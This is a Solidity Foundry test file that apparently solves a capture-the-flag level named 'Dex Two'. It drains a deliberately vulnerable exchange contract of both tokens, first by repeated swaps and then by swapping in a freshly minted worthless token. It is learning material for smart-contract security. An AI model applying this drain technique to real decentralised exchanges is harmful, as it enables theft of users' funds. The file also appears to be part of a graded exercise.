// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import {Test, console} from "forge-std/Test.sol";
import {DexTwo, SwappableTokenTwo} from "../src/DexTwo.sol";
import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";

contract DexTwoTest is Test {
    SwappableTokenTwo public swappabletoken1;
    SwappableTokenTwo public swappabletoken2;
    
    DexTwo public dexTwo;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dexTwo = new DexTwo();
        swappabletoken1 = new SwappableTokenTwo(address(dexTwo),"Swap","SW", 110);
        vm.label(address(swappabletoken1), "Token 1");
        swappabletoken2 = new SwappableTokenTwo(address(dexTwo),"Swap","SW", 110);
        vm.label(address(swappabletoken2), "Token 2");
        dexTwo.setTokens(address(swappabletoken1), address(swappabletoken2));

        dexTwo.approve(address(dexTwo), 100);
        dexTwo.add_liquidity(address(swappabletoken1), 100);
        dexTwo.add_liquidity(address(swappabletoken2), 100);

        vm.label(attacker, "Attacker");
        // Set up the attacker with some initial balance
        swappabletoken1.transfer(attacker, 10);
        swappabletoken2.transfer(attacker, 10);

        //DO_NOT_TOUCH
    }

    function test_Exploit() public {
         vm.startPrank(attacker);
        dexTwo.approve(address(dexTwo), type(uint256).max);

        while (swappabletoken1.balanceOf(address(dexTwo)) > 0) {
            if(swappabletoken1.balanceOf(attacker) > 0) {
                uint256 attackerBal = swappabletoken1.balanceOf(attacker);
                uint256 leftIndex2 = swappabletoken1.balanceOf(address(dexTwo));
                uint256 swapAmt = attackerBal > leftIndex2 ? leftIndex2 : attackerBal;
                dexTwo.swap(address(swappabletoken1), address(swappabletoken2), swapAmt);
            } else { uint256 attackerBal = swappabletoken2.balanceOf(attacker);
                uint256 leftIndex2 = swappabletoken2.balanceOf(address(dexTwo));
                uint256 swapAmt = attackerBal > leftIndex2 ? leftIndex2 : attackerBal;
                dexTwo.swap(address(swappabletoken2), address(swappabletoken1), swapAmt);
            }
        }

        SwappableTokenTwo swappabletoken3 = new SwappableTokenTwo(address(dexTwo), "Swap3", "SW3", 100);
        swappabletoken3.transfer(address(dexTwo), 1);
        swappabletoken3.approve(address(dexTwo), type(uint256).max);
        dexTwo.swap(address(swappabletoken3), address(swappabletoken2), swappabletoken3.balanceOf(address(dexTwo)));

        console.log("Attacker balance of token1: ", swappabletoken1.balanceOf(attacker));
        console.log("Attacker balance of token2: ", swappabletoken2.balanceOf(attacker));
        console.log("Dex balance of token1: ", swappabletoken1.balanceOf(address(dexTwo)));
        console.log("Dex balance of token2: ", swappabletoken2.balanceOf(address(dexTwo)));

        vm.stopPrank();


        is_Drained();
    }

    function is_Drained () internal view{
        require(swappabletoken1.balanceOf(address(dexTwo)) == 0);
        require(swappabletoken2.balanceOf(address(dexTwo)) == 0);
    }

}
